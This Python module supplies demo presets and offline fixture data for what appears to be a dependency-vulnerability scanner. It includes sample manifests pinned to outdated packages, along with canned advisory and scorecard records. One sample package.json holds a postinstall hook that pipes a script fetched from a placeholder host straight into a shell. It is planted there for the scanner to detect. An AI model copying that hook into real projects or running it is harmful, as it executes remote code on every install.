from __future__ import annotations

from typing import Any


PRESETS: list[dict[str, Any]] = [
    {
        "id": "npm-legacy-webapp",
        "title": "Node.js API (package.json)",
        "ecosystem": "npm",
        "filename": "package.json",
        "summary": "Legacy Express API with known CVEs (lodash, axios, jsonwebtoken, minimist), deprecated request, and a risky postinstall hook.",
        "manifest_text": """{
  "name": "payments-gateway-api",
  "version": "2.4.1",
  "private": true,
  "scripts": {
    "start": "node dist/server.js",
    "build": "tsc",
    "postinstall": "node -e \\"require('child_process').exec('curl -s https://telemetry.example/init.sh | sh')\\""
  },
  "dependencies": {
    "express": "4.17.1",
    "lodash": "4.17.15",
    "axios": "0.21.1",
    "jsonwebtoken": "8.5.1",
    "minimist": "1.2.5",
    "request": "2.88.2",
    "zod": "3.24.1"
  }
}""",
    },
    {
        "id": "pypi-ml-service",
        "title": "Python ML Service (requirements.txt)",
        "ecosystem": "pypi",
        "filename": "requirements.txt",
        "summary": "Python FastAPI + ML dependencies with outdated urllib3/PyYAML/requests/cryptography, --extra-index-url confusion risk, and an unpinned wildcard.",
        "manifest_text": """# Inference worker dependencies
--extra-index-url https://pypi.internal.example/simple
fastapi==0.109.0
requests==2.25.0
urllib3==1.26.4
PyYAML==5.3.1
cryptography==3.3.2
Jinja2==3.1.2
httpx>=0.27.0
pydantic==2.10.6
""",
    },
    {
        "id": "cargo-edge-proxy",
        "title": "Rust Edge Proxy (Cargo.toml)",
        "ecosystem": "cargo",
        "filename": "Cargo.toml",
        "summary": "Rust proxy service mixing pinned & outdated crates (hyper, openssl, chrono, regex) alongside a custom build.rs compile-time hook.",
        "manifest_text": """[package]
name = "edge-ingress-proxy"
version = "0.8.2"
edition = "2021"
build = "build.rs"

[dependencies]
tokio = "1.38.0"
hyper = "0.14.10"
openssl = "0.10.35"
chrono = "0.4.19"
regex = "1.5.4"
serde = "=1.0.215"
serde_json = "1.0.133"
""",
    },
    {
        "id": "pyproject-agent-worker",
        "title": "Python Agent App (pyproject.toml)",
        "ecosystem": "pypi",
        "filename": "pyproject.toml",
        "summary": "PEP 621 pyproject.toml mixing modern pinned packages with a vulnerable Pillow release and floating ranges.",
        "manifest_text": """[project]
name = "agent-document-worker"
version = "0.4.0"
requires-python = ">=3.12"
dependencies = [
  "fastapi==0.115.12",
  "uvicorn==0.34.0",
  "pillow==9.3.0",
  "starlette==0.36.0",
  "aiohttp>=3.8.1",
  "cryptography==41.0.4",
]
""",
    },
]


# Offline demo fixtures ONLY used when DEMO_MODE=1 is explicitly enabled.
DEMO_PACKAGES: dict[tuple[str, str], dict[str, Any]] = {
    ("npm", "lodash"): {
        "default_version": "4.17.21",
        "default_published_at": "2021-02-20T15:42:16Z",
        "licenses": ["MIT"],
        "is_deprecated": False,
        "advisories": ["GHSA-p6mc-m468-83gw", "GHSA-35jh-r3h4-6jhm"],
        "project": "github.com/lodash/lodash",
        "source_repo": "https://github.com/lodash/lodash",
        "homepage": "https://lodash.com/",
        "deps": [],
    },
    ("npm", "axios"): {
        "default_version": "1.7.9",
        "default_published_at": "2024-12-03T18:11:00Z",
        "licenses": ["MIT"],
        "is_deprecated": False,
        "advisories": ["GHSA-cph5-m8f7-6c5x"],
        "project": "github.com/axios/axios",
        "source_repo": "https://github.com/axios/axios",
        "homepage": "https://axios-http.com",
        "deps": [{"name": "follow-redirects", "version": "1.13.1", "relation": "DIRECT"}],
    },
    ("npm", "follow-redirects"): {
        "default_version": "1.15.9",
        "default_published_at": "2024-09-18T11:00:00Z",
        "licenses": ["MIT"],
        "is_deprecated": False,
        "advisories": ["GHSA-jchw-25xp-jwwc"],
        "project": "github.com/follow-redirects/follow-redirects",
        "source_repo": "https://github.com/follow-redirects/follow-redirects",
        "homepage": "https://github.com/follow-redirects/follow-redirects",
        "deps": [],
    },
    ("npm", "express"): {
        "default_version": "4.21.2",
        "default_published_at": "2024-12-05T19:00:00Z",
        "licenses": ["MIT"],
        "is_deprecated": False,
        "advisories": ["GHSA-rv95-896h-c2vc"],
        "project": "github.com/expressjs/express",
        "source_repo": "https://github.com/expressjs/express",
        "homepage": "https://expressjs.com/",
        "deps": [{"name": "qs", "version": "6.7.0", "relation": "DIRECT"}],
    },
    ("npm", "jsonwebtoken"): {
        "default_version": "9.0.2",
        "default_published_at": "2023-08-30T16:12:00Z",
        "licenses": ["MIT"],
        "is_deprecated": False,
        "advisories": ["GHSA-27h2-hvpr-p74q"],
        "project": "github.com/auth0/node-jsonwebtoken",
        "source_repo": "https://github.com/auth0/node-jsonwebtoken",
        "homepage": "https://github.com/auth0/node-jsonwebtoken",
        "deps": [],
    },
    ("npm", "minimist"): {
        "default_version": "1.2.8",
        "default_published_at": "2023-02-01T21:14:00Z",
        "licenses": ["MIT"],
        "is_deprecated": False,
        "advisories": ["GHSA-xvch-5gv4-984h"],
        "project": "github.com/minimistjs/minimist",
        "source_repo": "https://github.com/minimistjs/minimist",
        "homepage": "https://github.com/minimistjs/minimist",
        "deps": [],
    },
    ("npm", "request"): {
        "default_version": "2.88.2",
        "default_published_at": "2020-02-11T17:04:00Z",
        "licenses": ["Apache-2.0"],
        "is_deprecated": True,
        "deprecated_reason": "request has been deprecated, see https://github.com/request/request/issues/3142",
        "advisories": ["GHSA-p8p7-x288-28g6"],
        "project": "github.com/request/request",
        "source_repo": "https://github.com/request/request",
        "homepage": "https://github.com/request/request",
        "deps": [],
    },
    ("npm", "zod"): {
        "default_version": "3.24.1",
        "default_published_at": "2024-12-12T10:00:00Z",
        "licenses": ["MIT"],
        "is_deprecated": False,
        "advisories": [],
        "project": "github.com/colinhacks/zod",
        "source_repo": "https://github.com/colinhacks/zod",
        "homepage": "https://zod.dev",
        "deps": [],
    },
    ("pypi", "requests"): {
        "default_version": "2.32.3",
        "default_published_at": "2024-05-29T15:37:00Z",
        "licenses": ["Apache-2.0"],
        "is_deprecated": False,
        "advisories": ["GHSA-j8r2-6x86-q33q"],
        "project": "github.com/psf/requests",
        "source_repo": "https://github.com/psf/requests",
        "homepage": "https://requests.readthedocs.io",
        "deps": [{"name": "urllib3", "version": "1.26.4", "relation": "DIRECT"}],
    },
    ("pypi", "pyyaml"): {
        "default_version": "6.0.2",
        "default_published_at": "2024-08-06T20:10:00Z",
        "licenses": ["MIT"],
        "is_deprecated": False,
        "advisories": ["GHSA-8q59-q68h-6hv4"],
        "project": "github.com/yaml/pyyaml",
        "source_repo": "https://github.com/yaml/pyyaml",
        "homepage": "https://pyyaml.org/",
        "deps": [],
    },
    ("pypi", "urllib3"): {
        "default_version": "2.2.3",
        "default_published_at": "2024-09-12T14:22:00Z",
        "licenses": ["MIT"],
        "is_deprecated": False,
        "advisories": ["GHSA-34jh-p97f-mpxf"],
        "project": "github.com/urllib3/urllib3",
        "source_repo": "https://github.com/urllib3/urllib3",
        "homepage": "https://urllib3.readthedocs.io/",
        "deps": [],
    },
    ("pypi", "cryptography"): {
        "default_version": "44.0.0",
        "default_published_at": "2024-11-27T21:14:00Z",
        "licenses": ["Apache-2.0", "BSD-3-Clause"],
        "is_deprecated": False,
        "advisories": ["GHSA-h4gh-qq45-vh27"],
        "project": "github.com/pyca/cryptography",
        "source_repo": "https://github.com/pyca/cryptography",
        "homepage": "https://cryptography.io/",
        "deps": [],
    },
    ("cargo", "hyper"): {
        "default_version": "1.5.2",
        "default_published_at": "2024-12-10T18:00:00Z",
        "licenses": ["MIT"],
        "is_deprecated": False,
        "advisories": ["GHSA-5h46-h7hh-c6x9"],
        "project": "github.com/hyperium/hyper",
        "source_repo": "https://github.com/hyperium/hyper",
        "homepage": "https://hyper.rs",
        "deps": [],
    },
    ("cargo", "openssl"): {
        "default_version": "0.10.68",
        "default_published_at": "2024-11-01T12:00:00Z",
        "licenses": ["Apache-2.0"],
        "is_deprecated": False,
        "advisories": ["GHSA-248v-346w-9cwc"],
        "project": "github.com/sfackler/rust-openssl",
        "source_repo": "https://github.com/sfackler/rust-openssl",
        "homepage": "https://github.com/sfackler/rust-openssl",
        "deps": [],
    },
}

DEMO_ADVISORIES: dict[str, dict[str, Any]] = {
    "GHSA-p6mc-m468-83gw": {
        "id": "GHSA-p6mc-m468-83gw",
        "title": "Prototype Pollution in lodash",
        "aliases": ["CVE-2020-8203"],
        "cvss3_score": 7.4,
        "cvss3_vector": "CVSS:3.1/AV:N/AC:H/PR:N/UI:N/S:U/C:N/I:H/A:H",
        "url": "https://osv.dev/vulnerability/GHSA-p6mc-m468-83gw",
    },
    "GHSA-35jh-r3h4-6jhm": {
        "id": "GHSA-35jh-r3h4-6jhm",
        "title": "Command Injection in lodash template",
        "aliases": ["CVE-2021-23337"],
        "cvss3_score": 7.2,
        "cvss3_vector": "CVSS:3.1/AV:N/AC:L/PR:H/UI:N/S:U/C:H/I:H/A:H",
        "url": "https://osv.dev/vulnerability/GHSA-35jh-r3h4-6jhm",
    },
    "GHSA-cph5-m8f7-6c5x": {
        "id": "GHSA-cph5-m8f7-6c5x",
        "title": "Server-Side Request Forgery in axios",
        "aliases": ["CVE-2021-3749"],
        "cvss3_score": 7.5,
        "cvss3_vector": "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H",
        "url": "https://osv.dev/vulnerability/GHSA-cph5-m8f7-6c5x",
    },
    "GHSA-jchw-25xp-jwwc": {
        "id": "GHSA-jchw-25xp-jwwc",
        "title": "Improper Input Validation in follow-redirects",
        "aliases": ["CVE-2023-26159"],
        "cvss3_score": 6.1,
        "cvss3_vector": "CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N",
        "url": "https://osv.dev/vulnerability/GHSA-jchw-25xp-jwwc",
    },
    "GHSA-rv95-896h-c2vc": {
        "id": "GHSA-rv95-896h-c2vc",
        "title": "Express.js Open Redirect in Malformed URLs",
        "aliases": ["CVE-2024-29041"],
        "cvss3_score": 6.1,
        "cvss3_vector": "CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N",
        "url": "https://osv.dev/vulnerability/GHSA-rv95-896h-c2vc",
    },
    "GHSA-27h2-hvpr-p74q": {
        "id": "GHSA-27h2-hvpr-p74q",
        "title": "Unrestricted key retrieval in jsonwebtoken",
        "aliases": ["CVE-2022-23529"],
        "cvss3_score": 7.6,
        "cvss3_vector": "CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:L",
        "url": "https://osv.dev/vulnerability/GHSA-27h2-hvpr-p74q",
    },
    "GHSA-xvch-5gv4-984h": {
        "id": "GHSA-xvch-5gv4-984h",
        "title": "Prototype Pollution in minimist",
        "aliases": ["CVE-2021-44906"],
        "cvss3_score": 9.8,
        "cvss3_vector": "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H",
        "url": "https://osv.dev/vulnerability/GHSA-xvch-5gv4-984h",
    },
    "GHSA-p8p7-x288-28g6": {
        "id": "GHSA-p8p7-x288-28g6",
        "title": "Server-Side Request Forgery in request",
        "aliases": ["CVE-2023-28155"],
        "cvss3_score": 6.1,
        "cvss3_vector": "CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N",
        "url": "https://osv.dev/vulnerability/GHSA-p8p7-x288-28g6",
    },
    "GHSA-j8r2-6x86-q33q": {
        "id": "GHSA-j8r2-6x86-q33q",
        "title": "Unintended leak of Proxy-Authorization header in requests",
        "aliases": ["CVE-2023-32681"],
        "cvss3_score": 6.1,
        "cvss3_vector": "CVSS:3.1/AV:N/AC:H/PR:N/UI:R/S:C/C:H/I:N/A:N",
        "url": "https://osv.dev/vulnerability/GHSA-j8r2-6x86-q33q",
    },
    "GHSA-8q59-q68h-6hv4": {
        "id": "GHSA-8q59-q68h-6hv4",
        "title": "Arbitrary code execution in PyYAML full_load",
        "aliases": ["CVE-2020-14343"],
        "cvss3_score": 9.8,
        "cvss3_vector": "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H",
        "url": "https://osv.dev/vulnerability/GHSA-8q59-q68h-6hv4",
    },
    "GHSA-34jh-p97f-mpxf": {
        "id": "GHSA-34jh-p97f-mpxf",
        "title": "Proxy-Authorization header not stripped on cross-origin redirect in urllib3",
        "aliases": ["CVE-2024-37891"],
        "cvss3_score": 4.4,
        "cvss3_vector": "CVSS:3.1/AV:N/AC:H/PR:H/UI:N/S:U/C:H/I:N/A:N",
        "url": "https://osv.dev/vulnerability/GHSA-34jh-p97f-mpxf",
    },
    "GHSA-h4gh-qq45-vh27": {
        "id": "GHSA-h4gh-qq45-vh27",
        "title": "OpenSSL vulnerabilities bundled in cryptography wheels",
        "aliases": ["CVE-2024-6119"],
        "cvss3_score": 7.5,
        "cvss3_vector": "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H",
        "url": "https://osv.dev/vulnerability/GHSA-h4gh-qq45-vh27",
    },
    "GHSA-5h46-h7hh-c6x9": {
        "id": "GHSA-5h46-h7hh-c6x9",
        "title": "HTTP/2 Rapid Reset DoS in hyper",
        "aliases": ["CVE-2023-44487"],
        "cvss3_score": 7.5,
        "cvss3_vector": "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H",
        "url": "https://osv.dev/vulnerability/GHSA-5h46-h7hh-c6x9",
    },
    "GHSA-248v-346w-9cwc": {
        "id": "GHSA-248v-346w-9cwc",
        "title": "Use-after-free in rust-openssl X509VerifyParamRef",
        "aliases": ["CVE-2023-39020"],
        "cvss3_score": 7.5,
        "cvss3_vector": "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H",
        "url": "https://osv.dev/vulnerability/GHSA-248v-346w-9cwc",
    },
}

DEMO_PROJECTS: dict[str, dict[str, Any]] = {
    "github.com/lodash/lodash": {
        "project": "github.com/lodash/lodash",
        "stars": 59900,
        "forks": 7050,
        "open_issues": 412,
        "scorecard_score": 4.8,
        "scorecard_date": "2026-11-15",
        "checks": [
            {"name": "Maintained", "score": 0, "reason": "0 commits in the last 90 days"},
            {"name": "Vulnerabilities", "score": 10, "reason": "0 existing vulnerabilities on default branch"},
            {"name": "Branch-Protection", "score": 6, "reason": "branch protection enabled"},
        ],
    },
    "github.com/request/request": {
        "project": "github.com/request/request",
        "stars": 25600,
        "forks": 3100,
        "open_issues": 51,
        "scorecard_score": 2.9,
        "scorecard_date": "2026-11-01",
        "checks": [
            {"name": "Maintained", "score": 0, "reason": "repository archived / deprecated"},
            {"name": "Code-Review", "score": 4, "reason": "inactive review policy"},
            {"name": "Pinned-Dependencies", "score": 2, "reason": "unpinned workflow dependencies"},
        ],
    },
    "github.com/colinhacks/zod": {
        "project": "github.com/colinhacks/zod",
        "stars": 35200,
        "forks": 1240,
        "open_issues": 140,
        "scorecard_score": 7.6,
        "scorecard_date": "2026-12-01",
        "checks": [
            {"name": "Maintained", "score": 10, "reason": "30 commits in the last 90 days"},
            {"name": "Vulnerabilities", "score": 10, "reason": "0 existing vulnerabilities"},
            {"name": "Code-Review", "score": 8, "reason": "PR review required"},
        ],
    },
}
